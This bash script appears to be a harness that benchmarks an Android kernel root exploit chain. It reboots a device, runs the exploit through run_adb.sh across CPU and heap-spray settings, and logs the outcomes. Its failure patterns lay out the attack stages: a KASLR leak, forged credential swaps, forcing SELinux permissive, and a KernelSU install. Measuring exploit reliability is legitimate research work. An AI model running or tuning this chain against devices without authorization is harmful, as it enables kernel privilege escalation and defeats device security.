#!/usr/bin/env bash
# Measure the mode-specific KSU chain over a CPU x spray matrix.
#
# Modes (--mode, default real_cred):
#   real_cred    [verified]      forged-cred endgame + inline KSU (verified target full success)
#   tracefs      [non-mainline]  legacy tracefs direct-cred (maintained; 2026-11-22 rework 5/5)
#   no-tracefs   [non-mainline]  real_cred fork, swap + fork/exec KSU (maintained; 5/5 block)
#
# Every cell reboots first, runs
#   scripts/run_adb.sh --reboot --mode=<mode> --ksu --cpu <cpu> --spread <n> <ms>
# (plus --profile when given) and parses the unified telemetry:
#   [stats] mode=<mode> ksu=<0|1> cpu=<n> spray=<n> spread=<ms>
#   [step] permissive try <n>
#   [step] ksu-permissive try <n>
#   [+] ksu ready
# plus run_adb.sh's profile line and PARKED=1 line.  Results are appended to
# <out>/matrix.tsv:
#   time mode pm_backend profile profile_release release table cpu spray spread
#   rep rc result stats permissive_try ksu_permissive_try log
# Missing telemetry is recorded as "-", never as 0.
#
# Usage:
#   scripts/ksu_matrix.sh [--mode NAME] [--cpus "0 2 4 6"]
#                         [--sprays "4096 8192"] [--spread 300]
#                         [--reps 2] [--out DIR]
#
# Options:
#   --mode NAME     real_cred (default), tracefs or no-tracefs
#   --pm-backend NAME  auto (default), pm or binder (binder is opt-in)
#   --profile PATH  host JSON profile passed to run_adb.sh
#   --cpus LIST     CPUs to test (default: "0 2 4 6")
#   --sprays LIST   spray counts to test (default: "4096 8192")
#   --spread MS     spray spread in ms (default: 300)
#   --reps N        repetitions per cell (default: 2)
#   --out DIR       result directory (default: logs/ksu-matrix-<timestamp>)
#   -h, --help      show this help
#
# This reboots the device and triggers the exploit; run it only on a device
# that may reboot and whose state is recoverable.
set -u

REPO=$(cd "$(dirname "$0")/.." && pwd)
ADB=${ADB:-adb}
MODE=${MODE:-real_cred}
PM_BACKEND=${PM_BACKEND:-auto}
PROFILE=${PROFILE:-}
CPUS=${CPUS:-"0 2 4 6"}
SPRAYS=${SPRAYS:-"4096 8192"}
SPREAD=${SPREAD:-300}
REPS=${REPS:-2}
OUT=${OUT:-"$REPO/logs/ksu-matrix-$(date +%Y%m%d-%H%M%S)"}

usage() {
    awk 'NR > 1 { if ($0 !~ /^#/) exit; sub(/^# ?/, ""); print }' "$0"
}

while [ $# -gt 0 ]; do
    case "$1" in
        --mode)   MODE=${2:?missing mode}; shift 2 ;;
        --mode=*) MODE=${1#--mode=}; shift ;;
        --pm-backend) PM_BACKEND=${2:?missing backend}; shift 2 ;;
        --pm-backend=*) PM_BACKEND=${1#--pm-backend=}; shift ;;
        --profile) PROFILE=${2:?missing path}; shift 2 ;;
        --profile=*) PROFILE=${1#--profile=}; shift ;;
        --cpus)   CPUS=${2:?missing list}; shift 2 ;;
        --sprays) SPRAYS=${2:?missing list}; shift 2 ;;
        --spread) SPREAD=${2:?missing ms}; shift 2 ;;
        --reps)   REPS=${2:?missing count}; shift 2 ;;
        --out)    OUT=${2:?missing dir}; shift 2 ;;
        -h|--help) usage; exit 0 ;;
        *) echo "unknown option: $1" >&2; usage >&2; exit 2 ;;
    esac
done

case "$MODE" in
    real_cred|tracefs|no-tracefs) ;;
    *)
        echo "unknown mode: $MODE (use real_cred, tracefs or no-tracefs)" >&2
        usage >&2
        exit 2
        ;;
esac
case "$PM_BACKEND" in
    auto|pm|binder) ;;
    *)
        echo "unknown pm backend: $PM_BACKEND (use auto, pm or binder)" >&2
        usage >&2
        exit 2
        ;;
esac
case "$MODE" in
    tracefs)
        echo "[!] tracefs mode is non-mainline (maintained; 2026-11-22 rework 5/5)" >&2
        ;;
    no-tracefs)
        echo "[!] no-tracefs mode is non-mainline (maintained); its KSU path measured a 5/5 clean-boot block" >&2
        ;;
esac

# Binder matrix combinations are disabled for this test series; the binder
# backend remains available to run_adb.sh for one-off runs.
if [ "$PM_BACKEND" = binder ]; then
    echo "[skip] pm_backend=binder matrices are disabled"
    exit 0
fi

mkdir -p "$OUT"
TSV="$OUT/matrix.tsv"
HEADER=$'time\tmode\tpm_backend\tprofile\tprofile_release\trelease\ttable\tcpu\tspray\tspread\trep\trc\tresult\tstats\tpermissive_try\tksu_permissive_try\tlog'
IFS=$'\t' read -r -a HEADER_FIELDS <<<"$HEADER"
HEADER_COLS=${#HEADER_FIELDS[@]}
if [ -f "$TSV" ]; then
    IFS= read -r got <"$TSV" || got=""
    if [ "$got" != "$HEADER" ]; then
        echo "[-] $TSV has a different header; use a new --out" >&2
        exit 2
    fi
else
    printf '%s\n' "$HEADER" >"$TSV"
fi

wait_device() {
    command -v "$ADB" >/dev/null 2>&1 || return 0
    command "$ADB" wait-for-device >/dev/null 2>&1 || true
    for _ in $(seq 1 60); do
        [ "$(command "$ADB" shell getprop sys.boot_completed 2>/dev/null |
             tr -d '\r')" = 1 ] && return 0
        sleep 2
    done
    return 1
}

run_cell() {
    local cpu=$1 spray=$2 rep=$3
    local logdir="$OUT/logs-$MODE-cpu$cpu-spray$spray-rep$rep"
    local out="$logdir.out"
    local rc result log release table stats=missing
    local st_mode="" st_ksu="" st_cpu="" st_spray="" st_spread=""
    local profile="" profile_rel="" perm="" kperm=""
    local prof_args=()

    [ -n "$PROFILE" ] && prof_args=(--profile "$PROFILE")
    wait_device || echo "[!] device not ready before cpu=$cpu spray=$spray" >&2
    TIMEOUT=${TIMEOUT:-600} CACHE=0 "$REPO/scripts/run_adb.sh" \
        --reboot --mode="$MODE" --ksu --pm-backend="$PM_BACKEND" \
        "${prof_args[@]}" --cpu "$cpu" \
        --spread "$spray" "$SPREAD" \
        --log-dir "$logdir" --no-verify >"$out" 2>&1
    rc=$?
    log=$(sed -n 's/^=== rc=[0-9]* log=//p' "$out" | tail -1)
    # A pre-run refusal has no per-run log; point the row at the wrapper log.
    [ -n "$log" ] || log="$out"

    # The release is read after run_adb.sh's reboot, so it is the release
    # the cell actually ran on (fall back to a fresh query).
    release=$(sed -n 's/^=== device release=//p' "$out" | tail -1)
    if [ -z "$release" ]; then
        release=$(command "$ADB" shell uname -r 2>/dev/null | tr -d '\r' ||
                  true)
    fi
    if [ -n "$release" ]; then
        table="ko-syms-${release}.txt"
    else
        release="-"
        table="-"
    fi
    profile=$(sed -n 's/^=== profile host=\(.*\) device=.* release=.*$/\1/p' \
              "$out" | tail -1)
    profile_rel=$(sed -n 's/^=== profile host=.* release=\(.*\)$/\1/p' \
                  "$out" | tail -1)
    [ -n "$profile" ] || profile=-
    [ -n "$profile_rel" ] || profile_rel=-

    read -r st_mode st_ksu st_cpu st_spray st_spread <<<"$(awk '
        /^\[stats\] / {
            for (i = 2; i <= NF; i++) {
                split($i, a, "=")
                v[a[1]] = a[2]
            }
            for (k in v) sub(/\r$/, "", v[k])
            print v["mode"], v["ksu"], v["cpu"], v["spray"], v["spread"]
            exit
        }' "$out")"
    if [ -n "$st_mode" ]; then
        stats=ok
        [ "$st_mode" = "$MODE" ] || stats=mismatch
        [ "$st_ksu" = 1 ] || stats=mismatch
        [ "$st_cpu" = "$cpu" ] || stats=mismatch
        [ "$st_spray" = "$spray" ] || stats=mismatch
        [ "$st_spread" = "$SPREAD" ] || stats=mismatch
    fi

    perm=$(sed -n 's/^\[step\] permissive try \([0-9][0-9]*\)\r\{0,1\}$/\1/p' \
           "$out" | tail -1)
    kperm=$(sed -n 's/^\[step\] ksu-permissive try \([0-9][0-9]*\)\r\{0,1\}$/\1/p' \
            "$out" | tail -1)
    # Do not turn missing telemetry into a fake 0.
    [ -n "$perm" ] || perm=-
    [ -n "$kperm" ] || kperm=-

    # ready first, then the explanatory failures; PARKED is recorded before
    # the first fire, so checking it first would mask permissive/leak.
    # "base calibration leak failed" is transient when a later host line
    # follows, so only the terminal KASLR/calibration failures count as leak.
    if grep -q '^\[+\] ksu ready' "$out"; then
        result=ready
    elif grep -qE 'permissive write missed|permissive window failed|selinux_state write did not land|selinux uinput write failed' "$out"; then
        result=permissive
    elif grep -qE '^\[-\] KASLR leak failed|could not calibrate host anchor base' "$out"; then
        result=leak
    elif grep -qE '^\[-\] (bootstrap fire failed|self cell install failed|__per_cpu_offset read failed|per_cpu offsets invalid|init_cred read failed|init_cred content unexpected|rq->curr read failed|comm marker did not land|task pointer unverified|cred swap did not land|cred swap uinput write failed|real_cred did not take the forged cred|real_cred repair uinput write failed|setcon rejected|setcon did not reach the shell domain|outq disarm failed|capability set incomplete|uid write failed|uid probe failed|cred writes did not land|comm uinput write failed|uinput trigger unavailable|ksu: live-policy restore failed|ksu live-policy write failed|ksu fork failed|ksu loader failed)' "$out"; then
        result=chain
    elif grep -q '^\[-\] ksu failed' "$out"; then
        result=ksu
    elif grep -q 'PARKED=1' "$out"; then
        result=parked
    elif [ "$rc" = 255 ]; then
        result=panic
    else
        result=fail
    fi

    if [ "$profile_rel" = - ]; then
        echo "[!] no profile telemetry in $out (recorded as -)" >&2
    elif [ "$release" != - ] && [ "$profile_rel" != "$release" ]; then
        echo "[!] profile release $profile_rel != kernel release $release" >&2
    fi
    if [ "$stats" = missing ]; then
        echo "[!] no [stats] telemetry in $out (recorded as missing)" >&2
    elif [ "$stats" = mismatch ]; then
        echo "[!] [stats] mode/ksu/params mismatch in $out" >&2
    fi
    if [ "$perm" = - ] && [ "$kperm" = - ] && [ "$result" != parked ]; then
        echo "[!] no permissive-step telemetry in $out (recorded as -)" >&2
    fi

    local row=("$(date +%Y-%m-%dT%H:%M:%S)" "$MODE" "$PM_BACKEND" \
               "$profile" "$profile_rel" "$release" "$table" "$cpu" "$spray" \
               "$SPREAD" "$rep" "$rc" "$result" "$stats" "$perm" "$kperm" \
               "$log")
    if [ "${#row[@]}" -ne "$HEADER_COLS" ]; then
        echo "[-] matrix row has ${#row[@]} columns, header has $HEADER_COLS" >&2
        exit 2
    fi
    printf '%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\n' \
        "${row[@]}" >>"$TSV"
    printf 'mode=%s pm_backend=%s profile=%s cpu=%-2s spray=%-5s rep=%s rc=%s result=%-9s stats=%-8s permissive_try=%s ksu_permissive_try=%s\n' \
        "$MODE" "$PM_BACKEND" "$profile_rel" "$cpu" "$spray" "$rep" "$rc" \
        "$result" "$stats" "$perm" "$kperm"
}

for rep in $(seq 1 "$REPS"); do
    for cpu in $CPUS; do
        for spray in $SPRAYS; do
            run_cell "$cpu" "$spray" "$rep"
        done
    done
done

printf '[*] results: %s\n' "$TSV"
